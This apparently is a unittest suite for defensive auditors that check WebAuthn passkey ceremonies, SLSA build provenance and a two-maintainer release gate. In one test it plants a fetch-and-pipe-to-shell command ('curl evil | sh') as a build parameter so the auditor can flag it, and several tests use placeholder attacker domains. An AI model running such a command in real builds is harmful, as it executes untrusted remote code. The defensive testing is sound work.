#!/usr/bin/env python3
"""Comprehensive 76-Test Zero-Dependency Suite for Book106 WebAuthn & SLSA Engines.

Run strictly without bytecode:
    PYTHONDONTWRITEBYTECODE=1 python3 -B -m unittest discover -s code_samples -v
"""
from __future__ import annotations

import base64
import copy
import hashlib
import io
import json
import os
import struct
import sys
import tempfile
import unittest
from contextlib import redirect_stdout, redirect_stderr

THIS_DIR = os.path.dirname(os.path.abspath(__file__))
if THIS_DIR not in sys.path:
    sys.path.insert(0, THIS_DIR)

import webauthn_passkey_auditor as wa
import slsa_provenance_auditor as slsa
import zero_trust_release_gate as ztrg


class TestCBORAndCOSECodec(unittest.TestCase):
    """Tests 01-16: RFC 8949 Deterministic CBOR & RFC 9052 COSE_Key parsing."""

    def test_01_cbor_unsigned_int_boundaries(self):
        for val in (0, 1, 23, 24, 255, 256, 65535, 65536, 2**32 - 1, 2**32, 2**53):
            raw = wa.cbor_encode(val)
            decoded, dec = wa.cbor_decode(raw)
            self.assertEqual(decoded, val)
            self.assertEqual(dec.pos, len(raw))

    def test_02_cbor_negative_int_boundaries(self):
        for val in (-1, -7, -8, -24, -25, -35, -257, -65535, -1000000):
            raw = wa.cbor_encode(val)
            decoded, _ = wa.cbor_decode(raw)
            self.assertEqual(decoded, val)

    def test_03_cbor_bytes_and_text_strings(self):
        obj = {"bin": b"\x00\xff\x10\x20", "txt": "Zero-Dep WebAuthn Passkey"}
        decoded, _ = wa.cbor_decode(wa.cbor_encode(obj))
        self.assertEqual(decoded, obj)

    def test_04_cbor_nested_arrays_maps_bools_none(self):
        obj = [True, False, None, {"a": [1, -2, b"ok"]}, 3.14159]
        decoded, _ = wa.cbor_decode(wa.cbor_encode(obj))
        self.assertEqual(decoded[0], True)
        self.assertEqual(decoded[1], False)
        self.assertIsNone(decoded[2])
        self.assertEqual(decoded[3], {"a": [1, -2, b"ok"]})
        self.assertAlmostEqual(decoded[4], 3.14159, places=5)

    def test_05_cbor_ctap2_canonical_key_ordering(self):
        # CTAP2 sorts shorter encoded keys before longer encoded keys
        raw = wa.cbor_encode({"zeta": 1, "a": 2, 10: 3, -7: 4})
        _, dec = wa.cbor_decode(raw)
        self.assertEqual(dec.non_canonical_maps, [])

    def test_06_cbor_detects_non_canonical_map_order(self):
        # Manually craft map with keys "bb" then "a" (violates both CTAP2 & RFC8949)
        bad_map = b"\xa2" + wa.cbor_encode("bb") + wa.cbor_encode(1) + wa.cbor_encode("a") + wa.cbor_encode(2)
        _, dec = wa.cbor_decode(bad_map)
        self.assertTrue(len(dec.non_canonical_maps) >= 1)

    def test_07_cbor_detects_duplicate_map_keys(self):
        dup_map = b"\xa2" + wa.cbor_encode("k") + wa.cbor_encode(1) + wa.cbor_encode("k") + wa.cbor_encode(2)
        _, dec = wa.cbor_decode(dup_map)
        self.assertIn("k", dec.duplicate_map_keys)

    def test_08_cbor_rejects_indefinite_length(self):
        with self.assertRaises(wa.CBORError):
            wa.cbor_decode(b"\xbf\xff")

    def test_09_cbor_rejects_truncated_stream(self):
        with self.assertRaises(wa.CBORError):
            wa.cbor_decode(b"\x44abc")

    def test_10_cbor_rejects_excessive_nesting_depth(self):
        deep = b"\x81" * 25 + b"\x00"
        with self.assertRaises(wa.CBORError):
            wa.cbor_decode(deep)

    def test_11_cbor_semantic_tag_decode(self):
        tagged = b"\xc0" + wa.cbor_encode("2026-12-09T00:00:00Z")
        val, _ = wa.cbor_decode(tagged)
        self.assertEqual(val["__cbor_tag__"], 0)
        self.assertEqual(val["value"], "2026-12-09T00:00:00Z")

    def test_12_cbor_half_float_decode(self):
        # IEEE 754 binary16 for 1.5 is 0x3e00 -> 0xf9 0x3e 0x00
        val, _ = wa.cbor_decode(b"\xf9\x3e\x00")
        self.assertAlmostEqual(val, 1.5, places=4)

    def test_13_cose_parse_es256_p256(self):
        info = wa.parse_cose_key({1: 2, 3: -7, -1: 1, -2: b"\x01" * 32, -3: b"\x02" * 32})
        self.assertEqual(info.kty_name, "EC2")
        self.assertEqual(info.alg_name, "ES256")
        self.assertEqual(info.crv_name, "P-256")
        self.assertEqual((info.coord_len_x, info.coord_len_y), (32, 32))

    def test_14_cose_parse_eddsa_ed25519(self):
        info = wa.parse_cose_key({1: 1, 3: -8, -1: 6, -2: b"\x03" * 32})
        self.assertEqual(info.kty_name, "OKP")
        self.assertEqual(info.alg_name, "EdDSA")
        self.assertEqual(info.crv_name, "Ed25519")
        self.assertEqual(info.coord_len_x, 32)

    def test_15_cose_parse_rsa_2048(self):
        n = (1 << 2047).to_bytes(256, "big")
        info = wa.parse_cose_key({1: 3, 3: -257, -1: n, -2: (65537).to_bytes(3, "big")})
        self.assertEqual(info.kty_name, "RSA")
        self.assertEqual(info.rsa_mod_bits, 2048)
        self.assertEqual(info.rsa_exp, 65537)

    def test_16_b64url_roundtrip_and_error(self):
        data = b"\xfb\xff\xfe\x00\x01"
        enc = wa.b64url_encode(data)
        self.assertNotIn("=", enc)
        self.assertEqual(wa.b64url_decode(enc), data)
        with self.assertRaises(ValueError):
            wa.b64url_decode("")


class TestWebAuthnPasskeyAuditor(unittest.TestCase):
    """Tests 17-42: FIDO-001 through FIDO-020 registration & assertion audits."""

    def test_17_valid_es256_packed_registration_grade_a_plus(self):
        payload, policy = wa.build_synthetic_registration()
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertTrue(rep.passed)
        self.assertEqual(rep.grade, "A+")
        self.assertEqual(rep.score, 100)
        self.assertEqual(rep.cose_alg, "ES256")
        self.assertEqual(rep.findings, [])

    def test_18_valid_eddsa_registration(self):
        payload, policy = wa.build_synthetic_registration(alg=-8)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertTrue(rep.passed)
        self.assertEqual(rep.cose_alg, "EdDSA")

    def test_19_valid_es384_registration(self):
        payload, policy = wa.build_synthetic_registration(alg=-35)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertTrue(rep.passed)
        self.assertEqual(rep.cose_alg, "ES384")

    def test_20_valid_rsa2048_registration(self):
        payload, policy = wa.build_synthetic_registration(alg=-257, rsa_bits=2048)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertTrue(rep.passed)
        self.assertEqual(rep.cose_alg, "RS256")

    def test_21_valid_registration_with_cbor_extensions(self):
        payload, policy = wa.build_synthetic_registration(extensions={"credProtect": 3, "hmac-secret": True})
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertTrue(rep.passed)
        self.assertTrue(rep.flags_summary["ED"])

    def test_22_valid_authentication_assertion(self):
        payload, policy = wa.build_synthetic_assertion(sign_count=15, previous_sign_count=14)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertTrue(rep.passed)
        self.assertEqual(rep.score, 100)

    def test_23_fido001_malformed_client_data_json(self):
        payload, policy = wa.build_synthetic_registration()
        payload["clientDataJSON"] = wa.b64url_encode(b"{not-valid-json")
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-001", [f.rule_id for f in rep.findings])

    def test_24_fido002_ceremony_type_mismatch(self):
        payload, policy = wa.build_synthetic_registration()
        policy.expected_type = "webauthn.get"
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertIn("FIDO-002", [f.rule_id for f in rep.findings])

    def test_25_fido003_challenge_mismatch(self):
        payload, policy = wa.build_synthetic_registration()
        policy.expected_challenge_b64u = wa.b64url_encode(b"different-challenge-value-123456")
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-003", [f.rule_id for f in rep.findings])

    def test_26_fido004_short_challenge_entropy(self):
        payload, policy = wa.build_synthetic_registration(challenge_bytes=b"short8by")
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-004", [f.rule_id for f in rep.findings])

    def test_27_fido005_phishing_origin_mismatch(self):
        payload, policy = wa.build_synthetic_registration(origin="https://evil-phish.example")
        policy.expected_origin = "https://release.laabe-studio.example"
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-005", [f.rule_id for f in rep.findings])

    def test_28_fido006_cross_origin_iframe_rejected(self):
        payload, policy = wa.build_synthetic_registration(cross_origin=True)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-006", [f.rule_id for f in rep.findings])

    def test_29_fido007_insecure_http_origin(self):
        payload, policy = wa.build_synthetic_registration(origin="http://release.laabe-studio.example")
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-007", [f.rule_id for f in rep.findings])

    def test_30_fido008_trailing_bytes_in_attestation_cbor(self):
        payload, policy = wa.build_synthetic_registration()
        raw = wa.b64url_decode(payload["attestationObject"]) + b"\xde\xad"
        payload["attestationObject"] = wa.b64url_encode(raw)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-008", [f.rule_id for f in rep.findings])

    def test_31_fido010_truncated_authenticator_data(self):
        payload, policy = wa.build_synthetic_assertion()
        payload["authenticatorData"] = wa.b64url_encode(b"\x00" * 20)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-010", [f.rule_id for f in rep.findings])

    def test_32_fido011_rpid_hash_mismatch(self):
        payload, policy = wa.build_synthetic_assertion(rp_id="attacker.example")
        policy.expected_rp_id = "release.laabe-studio.example"
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-011", [f.rule_id for f in rep.findings])

    def test_33_fido012_missing_user_presence_flag(self):
        payload, policy = wa.build_synthetic_assertion(flags=wa.FLAG_UV)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-012", [f.rule_id for f in rep.findings])

    def test_34_fido013_missing_user_verification_when_required(self):
        payload, policy = wa.build_synthetic_assertion(flags=wa.FLAG_UP)
        policy.require_uv = True
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-013", [f.rule_id for f in rep.findings])

    def test_35_fido014_invalid_bs_without_be_invariant(self):
        payload, policy = wa.build_synthetic_assertion(flags=wa.FLAG_UP | wa.FLAG_UV | wa.FLAG_BS)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-014", [f.rule_id for f in rep.findings])

    def test_36_fido015_synced_passkey_blocked_when_hardware_bound_required(self):
        payload, policy = wa.build_synthetic_assertion(flags=wa.FLAG_UP | wa.FLAG_UV | wa.FLAG_BE | wa.FLAG_BS)
        policy.require_hardware_bound = True
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-015", [f.rule_id for f in rep.findings])

    def test_37_fido016_sign_count_clone_rollback_detected(self):
        payload, policy = wa.build_synthetic_assertion(sign_count=10, previous_sign_count=12)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-016", [f.rule_id for f in rep.findings])

    def test_38_fido016_zero_to_zero_sign_count_allowed_for_synced_passkeys(self):
        payload, policy = wa.build_synthetic_assertion(sign_count=0, previous_sign_count=0)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertTrue(rep.passed)

    def test_39_fido018_weak_rs1_and_short_rsa1024_rejected(self):
        p1, pol1 = wa.build_synthetic_registration(alg=-65535, rsa_bits=2048)
        r1 = wa.audit_webauthn_ceremony(p1, pol1)
        self.assertIn("FIDO-018", [f.rule_id for f in r1.findings])

        p2, pol2 = wa.build_synthetic_registration(alg=-257, rsa_bits=1024)
        r2 = wa.audit_webauthn_ceremony(p2, pol2)
        self.assertIn("FIDO-018", [f.rule_id for f in r2.findings])

    def test_40_fido019_aaguid_denylist_and_allowlist(self):
        aaguid = "f8a011f3-8c0a-4d15-8006-17111f9edc7d"
        payload, policy = wa.build_synthetic_registration(aaguid=aaguid)
        policy.denied_aaguids = (aaguid,)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertIn("FIDO-019", [f.rule_id for f in rep.findings])

        policy.denied_aaguids = ()
        policy.allowed_aaguids = ("00000000-0000-0000-0000-000000000001",)
        rep2 = wa.audit_webauthn_ceremony(payload, policy)
        self.assertIn("FIDO-019", [f.rule_id for f in rep2.findings])

    def test_41_fido020_none_attestation_rejected_when_enterprise_required(self):
        payload, policy = wa.build_synthetic_registration(fmt="none")
        policy.reject_none_attestation = True
        rep = wa.audit_webauthn_ceremony(payload, policy)
        self.assertFalse(rep.passed)
        self.assertIn("FIDO-020", [f.rule_id for f in rep.findings])

    def test_42_sarif_export_and_cli_self_demo(self):
        payload, policy = wa.build_synthetic_assertion(flags=wa.FLAG_UP)
        rep = wa.audit_webauthn_ceremony(payload, policy)
        sarif = wa.to_sarif(rep)
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertTrue(len(sarif["runs"][0]["results"]) >= 1)

        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = wa.main(["--self-demo"])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(buf.getvalue())["grade"], "A+")


class TestSLSAProvenanceAuditor(unittest.TestCase):
    """Tests 43-64: DSSE PAE, in-toto v1, SLSA v1.0 Level 0-3 & Sigstore Bundle."""

    def test_43_dsse_pae_exact_specification_format(self):
        pae = slsa.dsse_pae("http://example.com/HelloWorld", b"hello world")
        self.assertEqual(pae, b"DSSEv1 29 http://example.com/HelloWorld 11 hello world")

    def test_44_dsse_hmac_sign_and_verify_roundtrip(self):
        key = b"secret-signing-key-for-pae"
        env = slsa.sign_dsse_hmac_sha256(slsa.INTOTO_PAYLOAD_TYPE, b'{"ok":true}', key)
        ok, _ = slsa.verify_dsse_hmac_sha256(env, key)
        self.assertTrue(ok)
        ok_bad, _ = slsa.verify_dsse_hmac_sha256(env, b"wrong-key")
        self.assertFalse(ok_bad)

    def test_45_valid_slsa_l3_sigstore_bundle_passes_a_plus(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertTrue(rep.passed)
        self.assertEqual(rep.achieved_slsa_level, 3)
        self.assertEqual(rep.grade, "A+")
        self.assertEqual(rep.score, 100)

    def test_46_valid_raw_dsse_without_rekor_requirement(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(include_sigstore_bundle=False)
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertTrue(rep.passed)
        self.assertEqual(rep.achieved_slsa_level, 3)

    def test_47_slsa002_invalid_dsse_payload_type(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        doc["dsseEnvelope"]["payloadType"] = "application/json"
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertFalse(rep.passed)
        self.assertIn("SLSA-002", [f.rule_id for f in rep.findings])

    def test_48_slsa003_empty_signatures_rejected(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        doc["dsseEnvelope"]["signatures"] = []
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertFalse(rep.passed)
        self.assertIn("SLSA-003", [f.rule_id for f in rep.findings])

    def test_49_slsa004_tampered_payload_fails_hmac_pae(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        raw = base64.b64decode(doc["dsseEnvelope"]["payload"])
        tampered = raw.replace(b"v2.4.0", b"v9.9.9")
        doc["dsseEnvelope"]["payload"] = base64.b64encode(tampered).decode("ascii")
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertFalse(rep.passed)
        self.assertIn("SLSA-004", [f.rule_id for f in rep.findings])

    def test_50_slsa005_legacy_intoto_v01_rejected(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        stmt = json.loads(base64.b64decode(doc["dsseEnvelope"]["payload"]))
        stmt["_type"] = "https://in-toto.io/Statement/v0.1"
        payload_bytes = json.dumps(stmt).encode("utf-8")
        doc["dsseEnvelope"] = slsa.sign_dsse_hmac_sha256(slsa.INTOTO_PAYLOAD_TYPE, payload_bytes, policy.hmac_verification_key)
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-005", [f.rule_id for f in rep.findings])

    def test_51_slsa006_wrong_predicate_type_rejected(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        stmt = json.loads(base64.b64decode(doc["dsseEnvelope"]["payload"]))
        stmt["predicateType"] = "https://slsa.dev/provenance/v0.2"
        payload_bytes = json.dumps(stmt).encode("utf-8")
        doc["dsseEnvelope"] = slsa.sign_dsse_hmac_sha256(slsa.INTOTO_PAYLOAD_TYPE, payload_bytes, policy.hmac_verification_key)
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-006", [f.rule_id for f in rep.findings])

    def test_52_slsa008_artifact_sha256_mismatch_blocked(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        policy.expected_artifact_sha256 = "f" * 64
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertFalse(rep.passed)
        self.assertIn("SLSA-008", [f.rule_id for f in rep.findings])

    def test_53_slsa010_untrusted_build_type(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(build_type="https://evil.example/custom-build/v1")
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-010", [f.rule_id for f in rep.findings])

    def test_54_slsa012_unauthorized_source_fork_repo(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(source_repo="https://github.com/attacker-fork/passkeyguard-pro")
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertFalse(rep.passed)
        self.assertIn("SLSA-012", [f.rule_id for f in rep.findings])

    def test_55_slsa013_arbitrary_shell_override_parameter_blocked(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        stmt = json.loads(base64.b64decode(doc["dsseEnvelope"]["payload"]))
        stmt["predicate"]["buildDefinition"]["externalParameters"]["run_script"] = "curl evil | sh"
        pb = json.dumps(stmt).encode("utf-8")
        doc["dsseEnvelope"] = slsa.sign_dsse_hmac_sha256(slsa.INTOTO_PAYLOAD_TYPE, pb, policy.hmac_verification_key)
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-013", [f.rule_id for f in rep.findings])

    def test_56_slsa014_unpinned_dependency_blocked(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        stmt = json.loads(base64.b64decode(doc["dsseEnvelope"]["payload"]))
        stmt["predicate"]["buildDefinition"]["resolvedDependencies"].append({"uri": "pkg:oci/alpine@latest", "digest": {}})
        pb = json.dumps(stmt).encode("utf-8")
        doc["dsseEnvelope"] = slsa.sign_dsse_hmac_sha256(slsa.INTOTO_PAYLOAD_TYPE, pb, policy.hmac_verification_key)
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-014", [f.rule_id for f in rep.findings])
        self.assertLess(rep.achieved_slsa_level, 3)

    def test_57_slsa015_self_hosted_runner_rejected(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(builder_id="https://github.com/actions/runner/self-hosted-lab-01")
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertFalse(rep.passed)
        self.assertIn("SLSA-015", [f.rule_id for f in rep.findings])

    def test_58_slsa016_untrusted_builder_downgrades_level(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(builder_id="https://ci.unknown-vendor.example/builder/v1")
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertEqual(rep.achieved_slsa_level, 1)
        self.assertIn("SLSA-016", [f.rule_id for f in rep.findings])

    def test_59_slsa017_inverted_timestamps_detected(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(
            started_on="2026-12-09T04:00:00Z",
            finished_on="2026-12-09T03:00:00Z",
        )
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-017", [f.rule_id for f in rep.findings])

    def test_60_slsa018_unsupported_sigstore_media_type(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        doc["mediaType"] = "application/vnd.unknown.bundle"
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-018", [f.rule_id for f in rep.findings])

    def test_61_slsa020_missing_rekor_tlog_when_required(self):
        doc, policy = slsa.build_synthetic_slsa_bundle()
        doc["verificationMaterial"]["tlogEntries"] = []
        policy.require_rekor_transparency = True
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertFalse(rep.passed)
        self.assertIn("SLSA-020", [f.rule_id for f in rep.findings])

    def test_62_slsa021_oidc_issuer_mismatch(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(oidc_issuer="https://rogue-oidc.example")
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-021", [f.rule_id for f in rep.findings])

    def test_63_slsa022_oidc_san_outside_org(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(oidc_san="https://github.com/other-org/repo/.github/workflows/r.yml")
        rep = slsa.audit_slsa_provenance(doc, policy)
        self.assertIn("SLSA-022", [f.rule_id for f in rep.findings])

    def test_64_slsa_sarif_and_cli_self_demo(self):
        doc, policy = slsa.build_synthetic_slsa_bundle(source_repo="https://github.com/evil/repo")
        rep = slsa.audit_slsa_provenance(doc, policy)
        sarif = slsa.to_sarif(rep)
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertTrue(len(sarif["runs"][0]["results"]) >= 1)

        buf = io.StringIO()
        with redirect_stdout(buf):
            rc = slsa.main(["--self-demo"])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(buf.getvalue())["achieved_slsa_level"], 3)


class TestZeroTrustReleaseGate(unittest.TestCase):
    """Tests 65-76: Combined Passkey Quorum + SLSA v1.0 L3 Dual-Control Gate."""

    def test_65_valid_dual_maintainer_passkey_plus_slsa_l3_approved(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertTrue(rep.approved)
        self.assertEqual(rep.grade, "A+")
        self.assertEqual(rep.slsa_level, 3)
        self.assertEqual(len(rep.valid_approvers), 2)

    def test_66_challenge_derivation_is_domain_separated_and_deterministic(self):
        c1 = ztrg.derive_release_approval_challenge("v2.4.0", "a" * 64, "release.laabe-studio.example")
        c2 = ztrg.derive_release_approval_challenge("v2.4.0", "a" * 64, "release.laabe-studio.example")
        c3 = ztrg.derive_release_approval_challenge("v2.4.1", "a" * 64, "release.laabe-studio.example")
        self.assertEqual(c1, c2)
        self.assertNotEqual(c1, c3)
        self.assertEqual(len(c1), 32)

    def test_67_ztrg001_digest_drift_between_gate_and_slsa_blocked(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        gate_pol.artifact_sha256 = "0" * 64
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-001", [f.rule_id for f in rep.gate_findings])

    def test_68_ztrg002_slsa_failure_blocks_release_even_with_valid_passkeys(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        slsa_doc["verificationMaterial"]["tlogEntries"] = []
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-002", [f.rule_id for f in rep.gate_findings])

    def test_69_ztrg003_zero_approvals_rejected(self):
        _, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        rep = ztrg.evaluate_zero_trust_release_gate([], slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-003", [f.rule_id for f in rep.gate_findings])

    def test_70_ztrg004_unauthorized_maintainer_rejected(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        approvals[1]["maintainer"] = "mallory@evil.example"
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-004", [f.rule_id for f in rep.gate_findings])

    def test_71_ztrg005_duplicate_maintainer_cannot_satisfy_quorum(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        approvals[1]["maintainer"] = approvals[0]["maintainer"]
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-005", [f.rule_id for f in rep.gate_findings])
        self.assertIn("ZTRG-008", [f.rule_id for f in rep.gate_findings])

    def test_72_ztrg006_shared_hardware_credential_id_rejected(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        approvals[1]["credentialId"] = approvals[0]["credentialId"]
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-006", [f.rule_id for f in rep.gate_findings])

    def test_73_ztrg007_synced_passkey_rejected_for_hardware_bound_release_gate(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        challenge = ztrg.derive_release_approval_challenge(gate_pol.release_tag, gate_pol.artifact_sha256, gate_pol.rp_id)
        synced_assertion, _ = wa.build_synthetic_assertion(
            rp_id=gate_pol.rp_id,
            origin=gate_pol.origin,
            challenge_bytes=challenge,
            flags=wa.FLAG_UP | wa.FLAG_UV | wa.FLAG_BE | wa.FLAG_BS,
            sign_count=20,
            previous_sign_count=18,
        )
        approvals[1]["assertion"] = synced_assertion
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-007", [f.rule_id for f in rep.gate_findings])

    def test_74_ztrg007_replayed_passkey_from_different_artifact_blocked(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario()
        wrong_ch = ztrg.derive_release_approval_challenge(gate_pol.release_tag, "9" * 64, gate_pol.rp_id)
        replayed, _ = wa.build_synthetic_assertion(
            rp_id=gate_pol.rp_id,
            origin=gate_pol.origin,
            challenge_bytes=wrong_ch,
            flags=wa.FLAG_UP | wa.FLAG_UV,
            sign_count=20,
            previous_sign_count=18,
        )
        approvals[1]["assertion"] = replayed
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-007", [f.rule_id for f in rep.gate_findings])

    def test_75_ztrg009_release_tag_not_in_provenance_blocked(self):
        approvals, slsa_doc, slsa_pol, gate_pol = ztrg.build_synthetic_release_gate_scenario(release_tag="v9.9.9-unbuilt")
        rep = ztrg.evaluate_zero_trust_release_gate(approvals, slsa_doc, slsa_pol, gate_pol)
        self.assertFalse(rep.approved)
        self.assertIn("ZTRG-009", [f.rule_id for f in rep.gate_findings])

    def test_76_combined_cli_and_sarif_output(self):
        with tempfile.TemporaryDirectory() as td:
            sarif_path = os.path.join(td, "gate.sarif")
            buf = io.StringIO()
            with redirect_stdout(buf):
                rc = ztrg.main(["--self-demo", "--sarif", sarif_path])
            self.assertEqual(rc, 0)
            data = json.loads(buf.getvalue())
            self.assertTrue(data["approved"])
            self.assertEqual(data["grade"], "A+")
            with open(sarif_path, "r", encoding="utf-8") as sf:
                sdoc = json.load(sf)
            self.assertEqual(sdoc["version"], "2.1.0")


if __name__ == "__main__":
    unittest.main(verbosity=2)
